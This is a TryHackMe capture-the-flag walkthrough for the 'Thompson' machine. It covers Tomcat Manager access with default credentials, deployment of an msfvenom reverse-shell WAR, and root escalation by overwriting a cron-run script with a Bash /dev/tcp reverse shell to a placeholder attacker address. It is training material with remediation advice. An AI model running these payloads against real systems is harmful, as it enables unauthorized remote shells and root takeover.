# Thompson — TryHackMe Walkthrough

A walkthrough of the **Thompson** room on TryHackMe, covering network reconnaissance, Apache Tomcat enumeration, discovery of exposed/default Tomcat manager credentials, and deployment of a malicious WAR package to obtain an initial reverse shell. The Tomcat Manager application provides a WAR deployment interface; a reverse-shell WAR generated with `msfvenom` is uploaded and started to obtain a shell in the Tomcat service context.

After gaining access, the `jack` user's home directory contains the user flag. Local cron enumeration then reveals a root-owned scheduled task that changes to `/home/jack` and executes `id.sh` with Bash. Because the script is located in a directory writable by the compromised account, it can be overwritten with a reverse-shell command. When the root cron job executes the modified script, it connects back to the listener and provides root access.

> **Disclaimer:** This walkthrough is for the intentionally vulnerable TryHackMe lab only. Test only systems you own or have explicit permission to assess. Target addresses, credentials, callback addresses, and flags are lab-specific. Do not reuse lab credentials or payloads against third-party systems.

## Machine Information

| Property | Details |
|---|---|
| Platform | TryHackMe |
| Machine | Thompson |
| Difficulty | Easy |
| Operating System | Ubuntu (as identified in the SSH/Tomcat shell evidence) |
| Machine Type | Boot2Root |
| Primary Services | SSH (22), AJP13 (8009), HTTP/Tomcat (8080) |
| Web Server | Apache Tomcat 8.5.5 |
| Initial Weakness | Exposed Tomcat Manager access using weak/default credentials |
| Initial Access | Malicious WAR deployment |
| Initial User | Tomcat service account (`tomcat`) |
| User Flag | `/home/jack/user.txt` |
| Privilege Escalation | Root cron job executes writable `/home/jack/id.sh` |
| Final Access | Root |

## Scope

The assessment covers the target's exposed SSH, AJP13, and Apache Tomcat HTTP services; web directory enumeration on port `8080`; Tomcat error-page information disclosure; authentication to the Tomcat Manager interface; WAR deployment and execution; and local privilege escalation through a root-owned cron job. Post-exploitation activity is limited to reviewing the relevant cron configuration and validating whether the `id.sh` script executed by root can be modified by the compromised user.

## Objectives

- Enumerate exposed ports and identify service versions.
- Enumerate the Tomcat web service with Gobuster.
- Review the Tomcat error page for configuration and credential clues.
- Access the Tomcat Manager interface using the credentials discovered in the lab.
- Generate a reverse-shell WAR package with `msfvenom`.
- Start a Netcat listener and deploy the WAR through the Manager interface.
- Obtain an initial shell in the Tomcat service context.
- Locate and retrieve the user flag from `/home/jack/user.txt`.
- Inspect `/etc/crontab` and identify the root scheduled task.
- Determine that `/home/jack/id.sh` is executed by root.
- Replace the writable script with a reverse-shell command.
- Catch the root callback and retrieve `/root/root.txt`.

## Skills & Tools

`Nmap` · `Gobuster` · `Apache Tomcat` · `Tomcat Manager` · `AJP13` · `Credential Discovery` · `msfvenom` · `WAR Deployment` · `Netcat` · `Linux Cron` · `Bash` · `Linux File Permissions` · `Privilege Escalation`

## Attack Path

```text
Nmap reconnaissance
        |
        v
Identify SSH, AJP13 and Tomcat HTTP services
        |
        v
Gobuster enumeration on port 8080
        |
        v
Tomcat error page reveals credential/configuration clue
        |
        v
Access Tomcat Manager
        |
        v
Generate reverse-shell WAR with msfvenom
        |
        v
Upload and start WAR application
        |
        v
Initial shell as tomcat
        |
        v
Retrieve /home/jack/user.txt
        |
        v
Inspect /etc/crontab
        |
        v
Root cron executes /home/jack/id.sh
        |
        v
Overwrite writable id.sh with reverse shell
        |
        v
Root reverse shell
        |
        v
Retrieve /root/root.txt
```

## Walkthrough

### 1. Network Reconnaissance

Start with a full TCP port scan and service-version detection:

```bash
nmap -sC -sV -p- <TARGET_IP>
```

The report identifies three relevant services:

| Port | Service | Observation |
|---|---|---|
| 22 | SSH | OpenSSH 7.2p2 Ubuntu |
| 8009 | AJP13 | Apache Jserv Protocol |
| 8080 | HTTP | Apache Tomcat 8.5.5 |

The Tomcat service on port `8080` is the primary web attack surface. The AJP13 service on port `8009` is also exposed and should be included in the service inventory.

![Thompson walkthrough evidence 01](assets/thompson-stage-01.png)

### 2. Web Directory Enumeration

Enumerate the Tomcat web service with Gobuster:

```bash
gobuster dir -u http://<TARGET_IP>:8080/ \
  -w <WORDLIST_PATH>
```

The report identifies paths including `/docs`, `/examples`, and `/manager`. The Manager application is particularly important because it provides administrative functions for deploying and managing Tomcat applications.

![Thompson walkthrough evidence 02](assets/thompson-stage-02.png)

### 3. Initial Access — Tomcat Credential Discovery

Browse to the Tomcat Manager interface:

```text
http://<TARGET_IP>:8080/manager/html
```

The report captures an HTTP `401 Unauthorized` response and the Tomcat guidance page. The error response provides a clue about the manager application's role configuration and credentials. The lab's Tomcat configuration uses weak/default manager credentials, which are then used to authenticate to the Manager interface.

Do not publish recovered credentials in this repository. In a real deployment, default credentials must be changed and manager access should be restricted to trusted administrative networks.

![Thompson walkthrough evidence 03](assets/thompson-stage-03.png)

### 4. Generate a Reverse-Shell WAR Package

Once authenticated to the Tomcat Manager, prepare a WAR payload that will connect back to the attacking machine. The report uses `msfvenom` to generate a Java reverse-shell WAR file:

```bash
msfvenom -p java/jsp_shell_reverse_tcp \
  LHOST=<ATTACKER_IP> LPORT=9999 \
  -f war -o shell.java.war
```

Replace the callback address and port with values reachable from the lab target. The generated WAR is the application package that will be deployed through Tomcat Manager.

![Thompson walkthrough evidence 04](assets/thompson-stage-04.png)

### 5. Start the Netcat Listener

Before uploading and starting the WAR application, open a listener on the callback port:

```bash
nc -nvlp 9999
```

Keep the listener running while deploying the application.

![Thompson walkthrough evidence 05](assets/thompson-stage-05.png)

### 6. Upload and Start the WAR Application

In the Tomcat Manager interface, locate the **WAR file to deploy** section. Select the generated `shell.java.war` file and deploy it. Once the application appears in the application list, use its application path to start or access it, triggering the reverse-shell payload.

The screenshot shows the Manager deployment interface and the WAR upload controls.

![Thompson walkthrough evidence 06](assets/thompson-stage-06.png)

### 7. Initial Shell and User Flag

When the payload executes, the Netcat listener receives a connection from the target. Confirm the account context:

```bash
whoami
id
```

The report shows the initial shell running as the Tomcat service account. Upgrade the shell to a more interactive Bash session if needed:

```bash
python -c 'import pty; pty.spawn("/bin/bash")'
```

Then inspect the home directory and retrieve the user flag:

```bash
cd /home/jack
ls -la
cat user.txt
```

The report's screenshot shows the reverse-shell connection, the Tomcat account context, and the user flag under `/home/jack`. The flag value is intentionally omitted from this public write-up.

![Thompson walkthrough evidence 07](assets/thompson-stage-07.png)

### 8. Cron Enumeration — Identify the Root-Executed Script

Review the system-wide cron configuration:

```bash
cat /etc/crontab
```

The report identifies a scheduled root task that changes to `/home/jack` and executes `id.sh` using Bash:

```text
root    cd /home/jack && bash id.sh
```

This is the privilege-escalation opportunity. The script is executed as root, and the compromised account can modify the script in its home directory. A writable script that is invoked by a privileged scheduled task allows the lower-privileged user to control commands executed in the root context.

![Thompson walkthrough evidence 08](assets/thompson-stage-08.png)

### 9. Replace `id.sh` with a Reverse-Shell Command

The report overwrites `id.sh` with a Bash reverse-shell command that connects to the attacker's machine:

```bash
echo 'bash -i >& /dev/tcp/<ATTACKER_IP>/1234 0>&1' > /home/jack/id.sh
```

Use the attacker's reachable lab VPN address and the callback port selected for the listener. The command replaces the existing script contents, so this should only be performed on the assigned lab machine.

![Thompson walkthrough evidence 09](assets/thompson-stage-09.png)

### 10. Start the Root Callback Listener

Open a second Netcat listener on the port specified in the modified `id.sh`:

```bash
nc -nvlp 1234
```

Wait for the scheduled root cron task to execute the script. When it runs, the reverse-shell connection should arrive at the listener.

![Thompson walkthrough evidence 10](assets/thompson-stage-10.png)

### 11. Verify Root Access and Retrieve the Root Flag

When the callback arrives, verify the account identity:

```bash
whoami
id
```

The report confirms that the shell is running as `root`. Retrieve the root flag:

```bash
cat /root/root.txt
```

The final screenshot shows the root reverse shell and the root flag output. The flag value is intentionally omitted from this public write-up.

![Thompson walkthrough evidence 11](assets/thompson-stage-11.png)

## Key Technical Findings

| Finding | Severity | Impact |
|---|---|---|
| Tomcat Manager accessible with weak/default credentials | High | Allows unauthorized administrative access to the application manager |
| WAR deployment available to the compromised manager account | Critical | Enables deployment and execution of attacker-controlled application code |
| Root cron job executes `/home/jack/id.sh` | Critical | Creates a privileged execution path if the script is writable by a lower-privileged account |
| Privileged script stored in a user-writable directory | Critical | Allows modification of commands executed by the root scheduled task |

## Remediation Recommendations

- Replace all default and weak Tomcat credentials with unique, strong credentials.
- Remove unused Tomcat Manager accounts and restrict manager access to trusted administrative networks.
- Apply least privilege to Tomcat roles; do not grant deployment permissions to ordinary application users.
- Disable or remove the Tomcat Manager application when it is not required.
- Keep Apache Tomcat and its dependencies updated to supported versions.
- Restrict access to the AJP13 connector and disable it when it is not needed.
- Review cron jobs and ensure privileged scheduled tasks execute only root-owned scripts.
- Store root-executed scripts in directories that are not writable by unprivileged users.
- Set restrictive ownership and permissions on cron scripts and their parent directories.
- Use absolute paths for commands invoked by privileged scripts and validate any input they consume.
- Monitor changes to scheduled scripts and unexpected outbound connections from server processes.

## References

- [TryHackMe — Thompson](https://tryhackme.com/room/thompson)
- [Apache Tomcat Documentation](https://tomcat.apache.org/tomcat-8.5-doc/)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [Gobuster](https://github.com/OJ/gobuster)
- [Metasploit Framework — msfvenom](https://docs.metasploit.com/docs/using-metasploit/basics/how-to-use-msfvenom.html)
- [Netcat Manual](https://man7.org/linux/man-pages/man1/nc.1.html)
- [Linux crontab Manual](https://man7.org/linux/man-pages/man5/crontab.5.html)

---

*All 11 screenshots are embedded directly in this README using standard Markdown image syntax. Images are stored in `assets/` and follow the original DOCX order: Nmap service scan, Gobuster results, Tomcat unauthorized/error page and credential clue, msfvenom WAR generation, Netcat listener, Tomcat Manager WAR deployment interface, initial Tomcat shell and user flag, root cron configuration, modified id.sh reverse-shell command, root callback listener, and final root shell/root flag. Commands are copyable; target and callback addresses use placeholders, and recovered credentials and flags are omitted.*
